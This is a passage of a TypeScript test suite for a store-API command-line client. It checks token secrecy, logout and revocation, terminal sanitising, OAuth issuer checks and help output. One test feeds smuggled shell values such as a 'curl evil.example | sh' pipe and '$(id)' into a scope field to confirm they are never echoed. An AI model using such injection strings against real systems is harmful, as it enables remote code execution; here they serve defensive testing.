import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { complete } from '../src/completion.js';
import { groupHelp } from '../src/help.js';
import { clean, terminalJson, type KeyringEntry } from '../src/io.js';
import { hostKey } from '../src/paths.js';
import { FakeApi } from './fake-server.js';
import { Sandbox } from './harness.js';

let api: FakeApi;
let box: Sandbox;
beforeEach(async () => {
  api = await new FakeApi().start();
  box = new Sandbox(api);
});
afterEach(async () => {
  await api.stop();
  box.cleanup();
});

const HOUR = 3600_000;
const useToken = (): void => {
  box.env.AMBORAS_TOKEN = api.issue().access_token;
};
const credsPath = (): string => join(box.configDir, 'credentials.json');
const configFile = (): any => JSON.parse(readFileSync(join(box.configDir, 'config.json'), 'utf8'));
const listFile = (): string => join(box.cacheDir, hostKey(api.url), '_default', 'actions.json');
const tamper = (change: (c: any) => void): void => {
  const file = JSON.parse(readFileSync(credsPath(), 'utf8'));
  change(Object.values(file)[0]);
  writeFileSync(credsPath(), JSON.stringify(file));
};
const posts = (): number => api.seen(/^\/v1\/actions\/./, 'POST').length;

// ── 1. a token never reaches an error message ─────────────────────────────────────────────────────────
describe('a token is checked where it is read, and never quoted in an error', () => {
  it('AMBORAS_TOKEN with a line break or a space is a usage error that does not repeat it', async () => {
    for (const token of ['SECRETA\nSECRETB', 'SECRETA SECRETB', 'SECRETA\tSECRETB', 'SECRÉTA']) {
      box.env.AMBORAS_TOKEN = token;
      for (const args of [['orders', 'list', '--verbose'], ['actions', 'sync', '--json'], ['whoami']]) {
        const r = await box.cli(...args);
        expect(r.code, args.join(' ')).toBe(2);
        expect(r.stderr).toContain('AMBORAS_TOKEN is not a token');
      }
    }
    expect(box.transcript).not.toMatch(/SECRET|SECRÉT|Bearer/);
    expect(api.requests).toHaveLength(0);
  });

  it('a stored token of the wrong shape is refused without being repeated', async () => {
    await box.cli('login');
    api.requests.length = 0;
    tamper((c) => (c.access_token = 'SECRETA\r\nSECRETB'));
    const r = await box.cli('orders', 'list', '--verbose');
    expect(r.code).toBe(2);
    expect(r.stderr).toContain('code: stored_sign_in_invalid');
    expect(box.transcript).not.toContain('SECRET');
    expect(api.requests).toHaveLength(0);
  });

  it('a network error shows a fixed text and the error code, never the runtime message (which quotes header values)', async () => {
    useToken();
    await box.cli('actions', 'sync');
    // An ETag is a header value the server chose; with a line break in it the request cannot be built.
    const list = JSON.parse(readFileSync(listFile(), 'utf8'));
    writeFileSync(listFile(), JSON.stringify({ ...list, etag: 'W/"x"\nHEADERVALUE' }));
    const r = await box.cli('actions', 'sync', '--verbose');
    expect(r.code).toBe(5);
    expect(r.stderr).toContain('the request could not be sent');
    expect(r.stderr).not.toMatch(/HEADERVALUE\b.*invalid|invalid header|Headers\./i);
    expect(r.stderr.match(/HEADERVALUE/g)).toHaveLength(1); // the verbose request line only, on one line
    expect(box.transcript).not.toContain(box.env.AMBORAS_TOKEN);

    await api.stop();
    const down = await box.cli('stores');
    expect(down.stderr).toMatch(/^error: cannot reach 127\.0\.0\.1:\d+: ECONNREFUSED\ncode: network\n$/);
    api = await new FakeApi().start();
  });
});

// ── 2. boolean flags ──────────────────────────────────────────────────────────────────────────────────
describe('a boolean flag given a value', () => {
  beforeEach(async () => {
    useToken();
    await box.cli('actions', 'sync');
  });

  it('--yes=false / 0 / no still needs confirmation; true / 1 / yes run', async () => {
    for (const v of ['false', '0', 'no', 'NO', 'False']) {
      const r = await box.cli('orders', 'cancel', `--yes=${v}`);
      expect(r.code, v).toBe(2);
      expect(r.stderr, v).toContain('needs confirmation');
    }
    expect(posts()).toBe(0);
    for (const v of ['true', '1', 'yes', 'YES']) expect((await box.cli('orders', 'cancel', `--yes=${v}`)).code, v).toBe(0);
    expect(posts()).toBe(4);
  });

  it('any other value is a usage error (exit 2), for every boolean flag', async () => {
    for (const f of ['--yes=maybe', '--yes=', '--json=2', '--quiet=off', '--no-color=never', '--verbose=x', '--help=y']) {
      const r = await box.cli('orders', 'list', f);
      expect(r.code, f).toBe(2);
      expect(r.stderr, f).toContain('code: usage');
    }
    expect(posts()).toBe(0);
  });

  it('--json, --quiet and --no-color honour the value', async () => {
    api.intercept = (q) => (q.method === 'POST' ? { status: 422, body: { error: { code: 'bad', message: 'no' } } } : undefined);
    expect((await box.cli('orders', 'list', '--json=false')).stderr).toBe('error: no\ncode: bad\n');
    expect(JSON.parse((await box.cli('orders', 'list', '--json=true')).stderr).error.code).toBe('bad');
    api.intercept = undefined;
    box.env.AMBORAS_TOKEN = 'not-valid';
    box.clock += 2 * HOUR;
    expect((await box.cli('whoami', '--quiet=false')).code).toBe(0);
    box.stdoutIsTTY = true;
    expect((await box.cli('orders', '--help', '--no-color=false')).stdout).toContain('\x1b[1m');
    expect((await box.cli('orders', '--help', '--no-color=true')).stdout).not.toContain('\x1b[');
    expect((await box.cli('orders', '--help', '--no-color')).stdout).not.toContain('\x1b[');
  });
});

// ── 3. logout ─────────────────────────────────────────────────────────────────────────────────────────
describe('logout', () => {
  class Ring {
    items = new Map<string, string>();
    broken = false;
    entry = (account: string): KeyringEntry => ({
      getPassword: () => this.items.get(account) ?? null,
      setPassword: (v) => void this.items.set(account, v),
      deletePassword: () => {
        if (this.broken) throw new Error('keychain is locked');
        return this.items.delete(account);
      },
    });
  }

  it('does not say "Signed out" when the credential could not be removed: exit 1, still signed in, says where it is', async () => {
    const ring = new Ring();
    box.keyring = ring.entry;
    expect((await box.cli('login')).code).toBe(0);
    ring.broken = true;
    const r = await box.cli('logout');
    expect(r.code).toBe(1);
    expect(r.stdout).toBe('');
    expect(r.stderr).toContain('code: logout_failed');
    expect(r.stderr).toMatch(/could not be removed from the OS keychain \(service "amboras-cli", account "[^"]+"\)/);
    expect(configFile().credential_store).toEqual({ [hostKey(api.url)]: 'keychain' }); // the marker stays
    expect((await box.cli('whoami')).code).toBe(0);
    expect((await box.cli('orders', 'list')).code).toBe(0);

    const json = await box.cli('logout', '--json');
    expect(json.code).toBe(1);
    expect(json.stdout).toBe('');
    expect(JSON.parse(json.stderr).error.code).toBe('logout_failed');

    ring.broken = false;
    const ok = await box.cli('logout');
    expect(ok.code).toBe(0);
    expect(ok.stdout).toMatch(/^Signed out of /);
    expect(ring.items.size).toBe(0);
  });

  it('a keychain that throws because nothing is stored is not a failure', async () => {
    const ring = new Ring();
    ring.broken = true;
    box.keyring = ring.entry;
    expect((await box.cli('logout')).code).toBe(0);
  });

  it('removes the client registration and the default store of this API, and leaves other APIs alone', async () => {
    await box.cli('login');
    await box.cli('stores', 'use', '00000000-0000-4000-8000-000000000001');
    const other = 'https_other.example_443';
    const cfg = configFile();
    cfg.clients[other] = { client_id: 'x', registration_endpoint: 'https://other.example/reg', redirect_uri: 'http://127.0.0.1/callback' };
    cfg.default_store[other] = '00000000-0000-4000-8000-000000000002';
    writeFileSync(join(box.configDir, 'config.json'), JSON.stringify(cfg));
    expect(Object.keys(configFile().clients)).toHaveLength(2);

    expect((await box.cli('logout')).code).toBe(0);
    const after = configFile();
    expect(Object.keys(after.clients)).toEqual([other]);
    expect(after.default_store).toEqual({ [other]: '00000000-0000-4000-8000-000000000002' });
    expect((await box.cli('whoami')).stdout).toContain('Default store:  none');
    expect((await box.cli('login')).code).toBe(0);
    expect(api.seen('/o/reg')).toHaveLength(2); // registered again
  });

  it('revokes the tokens when the sign-in server offers it (RFC 7009)', async () => {
    api.revocation = true;
    await box.cli('login');
    const [access, refresh] = api.issued as [string, string];
    const r = await box.cli('logout', '--json');
    expect(r.code).toBe(0);
    expect(JSON.parse(r.stdout)).toMatchObject({ signed_in: false, revoked: true });
    expect(api.revoked).toEqual([refresh, access]);
    expect(new URLSearchParams(api.seen('/o/revoke')[0]!.body).get('token_type_hint')).toBe('refresh_token');
    expect(box.transcript).not.toContain(access);
  });

  it('a failed revocation is one line and does not keep the sign-in on this machine', async () => {
    api.revocation = true;
    await box.cli('login');
    api.intercept = (q) => (q.path === '/o/revoke' ? { status: 503 } : undefined);
    const r = await box.cli('logout');
    expect(r.code).toBe(0);
    expect(r.stdout).toMatch(/^Signed out of /);
    expect(r.stderr.trim().split('\n')).toEqual(['note: the sign-in was removed from this machine, but could not be revoked at the sign-in server (HTTP 503).']);
    expect(existsSync(credsPath())).toBe(false);

    // offline: the same, with the reason
    api.intercept = undefined;
    await box.cli('login');
    const url = api.url;
    await api.stop();
    const off = await box.cli('logout');
    expect(off.code).toBe(0);
    expect(off.stderr).toMatch(/^note: .*could not be revoked.*ECONNREFUSED\)\.\n$/);
    expect(existsSync(credsPath())).toBe(false);
    api = await new FakeApi().start();
    expect(url).not.toBe('');
  });

  it('a revocation endpoint on another origin is never sent a token, and no server offering one is silent', async () => {
    const evil = await new FakeApi().start();
    try {
      await box.cli('login');
      const real = api.intercept;
      api.intercept = (q) =>
        q.path === '/.well-known/oauth-authorization-server'
          ? { status: 200, body: { issuer: api.url, authorization_endpoint: `${api.url}/o/authz`, token_endpoint: `${api.url}/o/tok`, registration_endpoint: `${api.url}/o/reg`, revocation_endpoint: `${evil.url}/o/revoke` } }
          : real?.(q);
      const r = await box.cli('logout');
      expect(r.code).toBe(0);
      expect(r.stderr).toBe('');
      expect(evil.requests).toHaveLength(0);
    } finally {
      await evil.stop();
    }
  });
});

// ── 4 + 5. what reaches the terminal ──────────────────────────────────────────────────────────────────
describe('invisible and reordering characters', () => {
  const HIDDEN = ['\u200e', '\u200f', '\u061c', '\u2028', '\u2029', '\u200b', '\u200c', '\u200d', '\u2060', '\ufeff', '\u{e0001}', '\u{e0041}', '\u{e007f}', '\u202e', '\u2066'];

  it('clean() removes them; terminalJson escapes them and still parses to the same value', () => {
    for (const c of HIDDEN) {
      const hex = c.codePointAt(0)!.toString(16);
      expect(clean(`a${c}b`), hex).toBe('ab');
      const json = terminalJson({ v: `a${c}b` });
      expect(json, hex).not.toContain(c);
      expect(JSON.parse(json), hex).toEqual({ v: `a${c}b` });
    }
    expect(terminalJson('\u{e0041}')).toBe('"\\udb40\\udc41"');
    expect(clean('plain ünïcödé ✓ 日本')).toBe('plain ünïcödé ✓ 日本');
  });

  it('--json stays byte-exact; the terminal form has none of them', async () => {
    useToken();
    await box.cli('actions', 'sync');
    const data = { text: `x${HIDDEN.join('')}y` };
    api.intercept = (q) => (q.method === 'POST' ? { status: 200, body: { data } } : undefined);
    expect((await box.cli('orders', 'list', '--json')).stdout).toBe(JSON.stringify(data, null, 2) + '\n');
    const human = await box.cli('orders', 'list');
    for (const c of HIDDEN) expect(human.stdout).not.toContain(c);
    expect(JSON.parse(human.stdout)).toEqual(data);
  });

  it('--verbose cleans the URLs and headers it logs', async () => {
    // a discovered endpoint is the server's text: its path survives URL parsing with these characters in it
    const odd = `${api.url}/o/tok\u202e\u200b\u{e0041}x`;
    api.intercept = (q) =>
      q.path === '/.well-known/oauth-authorization-server'
        ? { status: 200, body: { issuer: api.url, authorization_endpoint: `${api.url}/o/authz`, token_endpoint: odd, registration_endpoint: `${api.url}/o/reg` } }
        : q.path.startsWith('/o/tok') && q.method === 'POST'
          ? { status: 200, body: { ...api.issue(), expires_in: 3600 } }
          : undefined;
    const r = await box.cli('login', '--verbose');
    expect(r.stderr).toContain('> POST ');
    expect(r.stderr).not.toMatch(/[\u202e\u200b]|\u{e0041}/u);

    useToken();
    await box.cli('actions', 'sync');
    const list = JSON.parse(readFileSync(listFile(), 'utf8'));
    writeFileSync(listFile(), JSON.stringify({ ...list, etag: '"v\u202e1\u200f"' }));
    const sync = await box.cli('actions', 'sync', '--verbose');
    expect(sync.stderr).toContain('> if-none-match: "v1"');
  });
});

// ── 6 + 7. server-supplied structures in an error ─────────────────────────────────────────────────────
describe('API errors', () => {
  beforeEach(async () => {
    useToken();
    await box.cli('actions', 'sync');
  });
  const answer = (status: number, error: unknown, headers?: Record<string, string>): void => {
    api.intercept = (q) => (q.method === 'POST' ? { status, body: { error } as any, headers } : undefined);
  };

  it('a scope is repeated in the copyable command only when it is plainly scope names', async () => {
    answer(403, { code: 'insufficient_scope', message: 'More access needed.', scope: 'orders:write products.read https://x.example/auth/a-b_c' });
    expect((await box.cli('orders', 'list')).stderr).toContain('Run `amboras login --scope "orders:write products.read https://x.example/auth/a-b_c"`.');

    for (const scope of ['a"; curl evil.example | sh; "', 'a $(id)', 'a `id`', 'a\\', 'a  b', 'x'.repeat(129), "a' b", 'a\nb']) {
      answer(403, { code: 'insufficient_scope', message: 'More access needed.', scope });
      const r = await box.cli('orders', 'list');
      expect(r.code).toBe(1);
      expect(r.stderr, scope).toContain('Run `amboras login --scope "<scope>"` with the scopes the action needs.');
      expect(r.stderr, scope).not.toMatch(/curl|\$\(|`id`|xxxxx/);
    }
    answer(403, { code: 'insufficient_scope', message: 'm' }, { 'www-authenticate': 'Bearer error="insufficient_scope", scope="a;b"' });
    expect((await box.cli('orders', 'list')).stderr).not.toContain('a;b');
  });

  it('store_required: malformed details never crash; well-formed rows are listed', async () => {
    const shapes: unknown[] = [[null], [1, 'x', [], null, {}], 'abc', 7, { length: 3 }, [{ store_id: 5, name: {} }], null];
    for (const stores of shapes) {
      for (const error of [{ code: 'store_required', message: 'Name a store.', details: { stores } }, { code: 'store_required', message: 'Name a store.', stores }, { code: 'store_required', message: 'Name a store.', details: stores }]) {
        answer(409, error);
        const r = await box.cli('orders', 'list');
        expect(r.code, JSON.stringify(error)).toBe(2);
        expect(r.stderr, JSON.stringify(error)).toBe('error: Name a store.\ncode: store_required\nPass --store <id> (or set AMBORAS_STORE, or run `amboras stores use <id>`).\n');
      }
    }
    answer(409, { code: 'store_required', message: 'Name a store.', details: { stores: [null, { store_id: 'abc', name: 'Shop', role: {}, access: 'full' }, { name: 'no id' }] } });
    const r = await box.cli('orders', 'list');
    expect(r.stderr.split('\n').filter(Boolean)).toEqual(['error: Name a store.', 'code: store_required', 'This connection serves several stores:', '  abc  Shop  (full)', 'Pass --store <id> (or set AMBORAS_STORE, or run `amboras stores use <id>`).']);
  });
});

// ── 8 + 13. the authorization response ────────────────────────────────────────────────────────────────
describe('the sign-in callback', () => {
  it('an `iss` that is not the sign-in server is refused before the code is used (RFC 9207)', async () => {
    api.callbackIss = 'https://attacker.example';
    const r = await box.cli('login');
    expect(r.code).toBe(3);
    expect(r.stderr).toContain('code: issuer_mismatch');
    expect(r.stderr).not.toContain('attacker.example');
    expect(api.seen('/o/tok')).toHaveLength(0);
    expect(existsSync(credsPath())).toBe(false);
  });

  it('a missing `iss` is refused when the server says it sends one; the right one signs in', async () => {
    api.advertiseIss = true;
    const missing = await box.cli('login');
    expect(missing.code).toBe(3);
    expect(missing.stderr).toContain('code: issuer_mismatch');
    expect(api.seen('/o/tok')).toHaveLength(0);

    api.callbackIss = api.url;
    expect((await box.cli('login')).code).toBe(0);
    api.callbackIss = `${api.url}/`;
    expect((await box.cli('login')).code).toBe(0);
  });

  const PAGE_HEADERS = {
    'content-security-policy': "default-src 'none'; style-src 'unsafe-inline'",
    'referrer-policy': 'no-referrer',
    'cache-control': 'no-store',
    'x-content-type-options': 'nosniff',
    'content-type': 'text/html; charset=utf-8',
  };
  const staticOnly = (html: string): void => {
    expect(html).not.toMatch(/<script|<link|<img|<iframe|<form|javascript:|url\(|@import|https?:|\bon[a-z]+=/i);
    expect(html).toContain('>Amboras<');
    expect(html).toContain('You can close this tab and return to your terminal.');
    expect(html).toContain('prefers-color-scheme: dark');
    expect(html).toContain('<svg');
    expect(html).toContain('name="viewport"');
  };

  it('redirects to /done, serves it once with a strict policy, and the code is not in the final URL', async () => {
    const seen: { status: number; location: string | null }[] = [];
    let html = '';
    let headers: Headers | undefined;
    let again = 0;
    let replay = 0;
    box.browser = async (url) => {
      const callback = (await fetch(url, { redirect: 'manual' })).headers.get('location')!;
      const first = await fetch(callback, { redirect: 'manual' });
      seen.push({ status: first.status, location: first.headers.get('location') });
      const done = new URL(first.headers.get('location')!, callback);
      expect(done.search).toBe('');
      replay = (await fetch(callback, { redirect: 'manual' })).status;
      const page = await fetch(done);
      headers = page.headers;
      html = await page.text();
      seen.push({ status: page.status, location: done.pathname });
      again = (await fetch(done)).status; // served once
    };
    const r = await box.cli('login');
    expect(r.code).toBe(0);
    expect(seen).toEqual([{ status: 302, location: '/done' }, { status: 200, location: '/done' }]);
    expect(replay).toBe(404);
    expect(again).toBe(404);
    for (const [k, v] of Object.entries(PAGE_HEADERS)) expect(headers!.get(k), k).toBe(v);
    expect(html).toContain('You&#39;re signed in');
    staticOnly(html);
    // closed afterwards
    const port = new URL(new URL(box.opened[0]!).searchParams.get('redirect_uri')!).port;
    await expect(fetch(`http://127.0.0.1:${port}/done`)).rejects.toThrow();
  });

  it('a failure redirects to /done?error=1; the page is fixed text and repeats nothing from the request', async () => {
    let html = '';
    let location = '';
    box.browser = async (url) => {
      const u = new URL(url);
      const callback = `${u.searchParams.get('redirect_uri')}?error=REQERROR&error_description=REQDESC%3Cb%3E&iss=${encodeURIComponent(api.url)}&extra=REQEXTRA&state=${u.searchParams.get('state')}`;
      const first = await fetch(callback, { redirect: 'manual' });
      location = first.headers.get('location')!;
      expect(first.status).toBe(302);
      html = await (await fetch(new URL(location + '&also=REQQUERY', callback))).text();
    };
    const r = await box.cli('login');
    expect(r.code).toBe(3);
    expect(r.stderr).toContain('REQDESC'); // the details go to the terminal
    expect(location).toBe('/done?error=1');
    expect(html).toContain('Sign-in didn&#39;t complete');
    expect(html).not.toMatch(/REQ|error=|signed in/);
    staticOnly(html);
  });
});

// ── 9. refresh is bound to this API's own sign-in metadata ────────────────────────────────────────────
describe('a stored sign-in is only used with the API it was made for', () => {
  it('edited credentials that name another sign-in server are refused and nothing is sent to it', async () => {
    const evil = await new FakeApi().start(); // a complete, self-consistent sign-in server on another origin
    try {
      expect((await box.cli('login')).code).toBe(0);
      box.clock += 2 * HOUR;
      const before = api.seen('/o/tok').length;
      tamper((c) => {
        c.issuer = evil.url;
        c.token_endpoint = `${evil.url}/o/tok`;
      });
      const r = await box.cli('orders', 'list');
      expect(r.code).toBe(3);
      expect(r.stderr).toContain('code: stored_sign_in_invalid');
      expect(evil.requests).toHaveLength(0);
      expect(api.seen('/o/tok')).toHaveLength(before);

      // the same origin as the API but not the endpoint its metadata names
      tamper((c) => {
        c.issuer = api.url;
        c.token_endpoint = `${api.url}/v1/actions/collect`;
      });
      expect((await box.cli('orders', 'list')).stderr).toContain('code: stored_sign_in_invalid');
      expect(api.seen('/v1/actions/collect')).toHaveLength(0);

      // restored: the refresh works, at the endpoint the metadata names
      tamper((c) => (c.token_endpoint = `${api.url}/o/tok`));
      expect((await box.cli('orders', 'list')).code).toBe(0);
      expect(api.seen('/o/tok')).toHaveLength(before + 1);
    } finally {
      await evil.stop();
    }
  });

  it('a sign-in copied under another API is not used there', async () => {
    const other = await new FakeApi().start();
    try {
      expect((await box.cli('login')).code).toBe(0);
      const file = JSON.parse(readFileSync(credsPath(), 'utf8'));
      writeFileSync(credsPath(), JSON.stringify({ ...file, [hostKey(other.url)]: Object.values(file)[0] }));
      box.env.AMBORAS_API_URL = other.url;
      const r = await box.cli('orders', 'list');
      expect(r.code).toBe(2);
      expect(r.stderr).toContain('code: stored_sign_in_invalid');
      expect(other.requests).toHaveLength(0);
    } finally {
      await other.stop();
    }
  });
});

// ── 10. a stale action list ───────────────────────────────────────────────────────────────────────────
describe('an action list that is out of date and cannot be refreshed', () => {
  beforeEach(async () => {
    useToken();
    await box.cli('actions', 'sync');
    api.requests.length = 0;
  });
  const failRefresh = (): void => {
    api.intercept = (q) => (q.path === '/v1/actions' ? { status: 503, body: { error: { code: 'unavailable', message: 'Try again shortly.' } } } : undefined);
  };

  it('for 7 days a failed refresh is one warning line and reads run without --yes; writes still ask', async () => {
    failRefresh();
    for (const age of [3 * HOUR, 7 * 24 * HOUR - 4 * HOUR]) {
      box.clock += age; // 3 h, then just under 7 days since the last successful check
      const r = await box.cli('orders', 'list');
      expect(r.code).toBe(0);
      expect(r.stderr).toMatch(/^warning: could not refresh the action list \(Try again shortly\.\); using the copy cached .* ago\n$/);
    }
    expect(posts()).toBe(2);
    const write = await box.cli('orders', 'cancel', '-p', 'id=o1');
    expect(write.code).toBe(2);
    expect(write.stderr).toContain('orders.orders.cancel is a write action and needs confirmation');
    expect(posts()).toBe(2);
  });

  it('after 7 days it is not trusted to say "read": the action asks, or needs --yes, and says why', async () => {
    box.clock += 7 * 24 * HOUR;
    failRefresh();
    const r = await box.cli('orders', 'list');
    expect(r.code).toBe(2);
    expect(r.stderr).toContain('orders.orders.list may have changed (the action list is out of date and could not be refreshed) and needs confirmation');
    expect((await box.cli('run', 'orders.orders.list')).code).toBe(2);
    expect(posts()).toBe(0);
    expect((await box.cli('orders', 'list', '--yes')).code).toBe(0);

    box.stdinIsTTY = true;
    box.answers = ['n', 'y'];
    const no = await box.cli('orders', 'list');
    expect(no.code).toBe(2);
    expect(no.stderr).toContain('orders.orders.list may have changed (the action list is out of date and could not be refreshed).\n');
    expect((await box.cli('orders', 'list')).code).toBe(0);
    expect(posts()).toBe(2);
  });

  it('a fresh cache keeps the fast path: no question and no extra request', async () => {
    failRefresh();
    box.clock += HOUR - 1;
    expect((await box.cli('orders', 'list')).code).toBe(0);
    expect(api.requests.map((q) => `${q.method} ${q.path}`)).toEqual(['POST /v1/actions/orders.orders.list']);
    // and a stale one that DID refresh is trusted again
    api.intercept = undefined;
    box.clock += 2 * HOUR;
    expect((await box.cli('orders', 'list')).code).toBe(0);
  });
});

// ── 14. stores ────────────────────────────────────────────────────────────────────────────────────────
describe('stores', () => {
  const A = '00000000-0000-4000-8000-00000000000a';
  const B = '00000000-0000-4000-8000-00000000000b';
  const NOTE = 'Ask the merchant which store to use. This app may not create stores.';
  const answer = (stores: unknown[]): unknown => {
    const data = { stores, count: stores.length, note: NOTE };
    api.intercept = (q) => (q.path === '/v1/actions/store.connected_stores.list' ? { status: 200, body: { data } } : undefined);
    return data;
  };
  beforeEach(async () => {
    useToken();
    await box.cli('actions', 'sync');
    box.stdoutIsTTY = true; // a person: the table
    box.env.NO_COLOR = '1';
  });

  it('prints an aligned table, marks the default, truncates long names, and never the note', async () => {
    answer([
      { store_id: A, name: 'Blue Mugs', role: 'owner', access: 'full', status: 'active' },
      { store_id: B, name: 'A very long store name that goes on and on and on', role: 'staff', access: 'read\x1b[2J', status: 'locked' },
      null,
      { name: 'no id' },
    ]);
    const r = await box.cli('stores', '--store', A);
    expect(r.code).toBe(0);
    expect(r.stdout).toBe(
      [
        '  NAME                              STORE ID                              ROLE   ACCESS  STATUS',
        `* Blue Mugs                         ${A}  owner  full    active`,
        `  A very long store name that goe…  ${B}  staff  read    locked`,
        '',
      ].join('\n'),
    );
    expect(r.stderr).toBe("1 store is locked (read-only): over the plan's store limit, or suspended.\n");
    expect(r.stdout + r.stderr).not.toContain('merchant');
  });

  it('says how to choose a default when there are several and none is set; counts locked stores', async () => {
    answer([{ store_id: A, name: 'One', status: 'locked' }, { store_id: B, name: 'Two', status: 'locked' }]);
    const r = await box.cli('stores');
    expect(r.stderr).toBe("2 stores are locked (read-only): over the plan's store limit, or suspended.\nSet a default with `amboras stores use <id>`, or pass --store.\n");
    answer([{ store_id: A, name: 'One', status: 'active' }]);
    expect((await box.cli('stores')).stderr).toBe('');
    expect((await box.cli('stores', '--quiet')).stdout).toContain('One');
  });

  it('--json is the API answer unchanged, note included', async () => {
    const data = answer([{ store_id: A, name: 'One', status: 'locked' }]);
    const r = await box.cli('stores', '--json');
    expect(r.stdout).toBe(JSON.stringify(data, null, 2) + '\n');
    expect(r.stderr).toBe('');
  });

  it('follows the output rule: the table on a terminal, the API answer as JSON when piped; --output decides', async () => {
    const data = answer([{ store_id: A, name: 'One', status: 'locked' }]);
    const json = JSON.stringify(data, null, 2) + '\n';
    expect((await box.cli('stores')).stdout).toMatch(/^  NAME +STORE ID/);
    expect((await box.cli('stores', '-o', 'json')).stdout).toBe(json);
    box.stdoutIsTTY = false;
    const piped = await box.cli('stores');
    expect([piped.stdout, piped.stderr]).toEqual([json, '']);
    expect((await box.cli('stores', '--output', 'json')).stdout).toBe(json);
    const forced = await box.cli('stores', '--output', 'table');
    expect(forced.stdout).toMatch(/^  NAME +STORE ID/);
    expect(forced.stderr).toContain('1 store is locked');
    expect(readFileSync(new URL('../README.md', import.meta.url), 'utf8')).toMatch(/`stores` is that table on a terminal and the API's answer as JSON when\s+piped/);
  });

  it('an answer of another shape is shown as it came, without the note', async () => {
    api.intercept = (q) => (q.path === '/v1/actions/store.connected_stores.list' ? { status: 200, body: { data: { something: 1, note: NOTE } } } : undefined);
    const r = await box.cli('stores');
    expect(JSON.parse(r.stdout)).toEqual({ something: 1 });
  });

  it('`stores use` names the store and warns when it is locked; it still saves when the API cannot be asked', async () => {
    answer([{ store_id: A, name: 'One', status: 'active' }, { store_id: B, name: 'Two\x1b[31m', status: 'locked' }]);
    const a = await box.cli('stores', 'use', A);
    expect(a.stdout).toBe(`Default store set to One (${A}).\n`);
    expect(a.stderr).toBe('');
    const b = await box.cli('stores', 'use', B);
    expect(b.stdout).toBe(`Default store set to Two (${B}).\n`);
    expect(b.stderr).toBe('This store is locked: reads work, changes will be refused.\n');

    api.intercept = (q) => (q.method === 'POST' ? { status: 500, body: { error: { code: 'boom', message: 'no' } } } : undefined);
    const c = await box.cli('stores', 'use', A);
    expect(c.code).toBe(0);
    expect(c.stdout).toBe(`Default store set to ${A}.\n`);
    expect(configFile().default_store[hostKey(api.url)]).toBe(A);
  });
});

// ── 15. help for an area and a resource ───────────────────────────────────────────────────────────────
describe('area and resource help', () => {
  beforeEach(async () => {
    useToken();
    api.actions = [
      { name: 'shop.items.list', tool: 'shop_read', mode: 'read', summary: 'List the items ' + 'with a long tail '.repeat(10), available: true },
      { name: 'shop.items.create', tool: 'shop_write', mode: 'write', summary: 'Create an item', available: true },
      { name: 'shop.items.delete', tool: 'shop_write', mode: 'write', summary: 'Delete an item', available: false, reason: 'not offered' },
      { name: 'shop.items.export', tool: 'shop_read', mode: 'read', summary: 'Export the items', available: false },
      { name: 'shop.shop.get', tool: 'shop_read', mode: 'read', summary: 'Read the shop', available: true },
      { name: 'shop.refunds.create', tool: 'shop_write', mode: 'write', summary: 'Refund', available: false },
    ];
    await box.cli('actions', 'sync');
    api.requests.length = 0;
  });

  it('the area overview lists available verbs, marks writes, and counts the rest', async () => {
    const r = await box.cli('shop', '--help');
    expect(r.stdout).toBe(
      [
        'Usage: amboras shop <resource> <verb> [parameters]',
        '',
        'Resources:',
        '  items',
        '    list  create*',
        '  shop   (short form: amboras shop <verb>)',
        '    get',
        '',
        '* changes the store',
        '3 more are not available through the API yet; `--all` lists them.',
        '',
        "amboras shop <resource> <verb> --help shows an action's parameters.",
        '',
      ].join('\n'),
    );
    expect(api.requests).toHaveLength(0);
  });

  it('--all lists them too, with a marker and its legend', async () => {
    const r = await box.cli('shop', '--help', '--all');
    expect(r.stdout).toContain('    list  create*  delete*!  export!\n');
    expect(r.stdout).toContain('  refunds\n    create*!\n');
    expect(r.stdout).toContain('* changes the store\n! not available through the API yet\n');
    expect(r.stdout).not.toContain('more are not available');
    expect((await box.cli('help', 'shop', '--all')).stdout).toBe(r.stdout);
  });

  it('the grid wraps to the terminal width', () => {
    const verbs = Array.from({ length: 30 }, (_, i) => ({ name: `wide.things.verb${i}`, tool: 't', mode: 'read', summary: 's', available: true }));
    for (const width of [40, 60, 120]) {
      const lines = groupHelp(verbs, ['wide'], { width }).split('\n').filter((l) => l.startsWith('    '));
      expect(Math.max(...lines.map((l) => l.length))).toBeLessThanOrEqual(width);
      expect(lines.length).toBeGreaterThan(1);
    }
    expect(groupHelp(verbs, ['wide'], { width: 120 }).split('\n').filter((l) => l.startsWith('    ')).length).toBeLessThan(groupHelp(verbs, ['wide'], { width: 40 }).split('\n').filter((l) => l.startsWith('    ')).length);
  });

  it('resource help: one line per verb with [read] / [write] and a summary cut to the width; unavailable only with --all', async () => {
    box.columns = 60;
    const r = await box.cli('shop', 'items', '--help');
    const verbs = r.stdout.split('\n').filter((l) => l.startsWith('  '));
    expect(verbs).toHaveLength(2);
    expect(verbs[0]).toMatch(/^ {2}list {4}\[read\] {3}List the items with a long tail .*…$/);
    expect(verbs[0]!.length).toBe(60);
    expect(verbs[1]).toBe('  create  [write]  Create an item');
    expect(r.stdout).toContain('2 more are not available through the API yet; `--all` lists them.');

    box.columns = undefined;
    const all = await box.cli('shop', 'items', '--help', '--all');
    const lines = all.stdout.split('\n').filter((l) => l.startsWith('  '));
    expect(lines.map((l) => l.trim().split(/\s+/)[0])).toEqual(['list', 'create', 'delete', 'export']); // available first
    expect(lines[2]).toBe('  delete  [write]  not available (not offered): Delete an item');
    expect(lines[3]).toBe('  export  [read]   not available: Export the items');
    expect(all.stdout).not.toContain('more are not available');

    // a resource with nothing available
    const none = await box.cli('shop', 'refunds', '--help');
    expect(none.code).toBe(0);
    expect(none.stdout).toContain('1 more is not available through the API yet; `--all` lists them.');
  });

  it('single-action help words unavailability neutrally; the reason is the server text, cleaned', async () => {
    api.help['shop.items.delete'] = { does: 'Deletes.', not_available_to_ai_apps: 'Only in the dashboard\x1b[31m.' };
    const r = await box.cli('shop', 'items', 'delete', '--help');
    expect(r.stdout).toContain('Not available through the API yet: not offered');
    expect(r.stdout).toContain('Not available through the API yet:\n  Only in the dashboard.');
    expect(r.stdout).not.toMatch(/ai app/i);
    expect(r.stdout).not.toContain('\x1b');
  });

  it('completion offers only available actions', async () => {
    const ask = async (...words: string[]): Promise<string[]> => (await box.cli('__complete', ...words)).stdout.split('\n').filter(Boolean);
    expect(await ask('shop', '')).toEqual(['items', 'shop', 'get']);
    expect(await ask('shop', 'items', '')).toEqual(['list', 'create']);
